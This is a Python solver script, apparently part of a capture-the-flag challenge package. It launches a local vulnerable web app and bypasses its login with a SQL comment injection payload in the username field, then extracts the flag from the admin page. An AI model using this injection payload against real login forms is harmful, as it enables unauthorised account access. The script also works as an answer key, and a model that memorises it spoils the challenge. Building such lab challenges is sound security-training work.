from __future__ import annotations

import os
import re
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import requests


def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def _http() -> requests.Session:
    s = requests.Session()
    s.trust_env = False
    return s


def _solve_url(base_url: str, design: dict[str, Any]) -> tuple[str, list[str]]:
    admin_user = design["entities"]["admin_user"]
    sess = _http()
    resp = sess.post(
        f"{base_url}/login",
        data={"username": f"{admin_user}' -- ", "password": "x"},
        allow_redirects=True,
        timeout=5,
    )
    match = re.search(r"CTF\{[0-9a-f]+\}", resp.text)
    if not match:
        raise AssertionError("Flag not found on /admin after login bypass")
    return match.group(0), ["open /login", "submit SQL comment bypass payload", "read /admin"]


def solve(target: Any, design: dict[str, Any], test_flag: str = "CTF{0123456789abcdef01234567}") -> tuple[str, list[str]]:
    if isinstance(target, str) and target.startswith("http"):
        return _solve_url(target.rstrip("/"), design)

    app_dir = Path(target)
    port = _free_port()
    env = dict(os.environ, FLAG=test_flag, PORT=str(port), DB_PATH=str(app_dir / "runtime.db"))
    proc = subprocess.Popen(
        [sys.executable, str(app_dir / "app.py")],
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    base = f"http://127.0.0.1:{port}"
    http = _http()
    try:
        for _ in range(40):
            try:
                if http.get(f"{base}/healthz", timeout=0.5).status_code == 200:
                    break
            except Exception:
                time.sleep(0.1)
        return _solve_url(base, design)
    finally:
        proc.terminate()
        proc.wait(timeout=5)
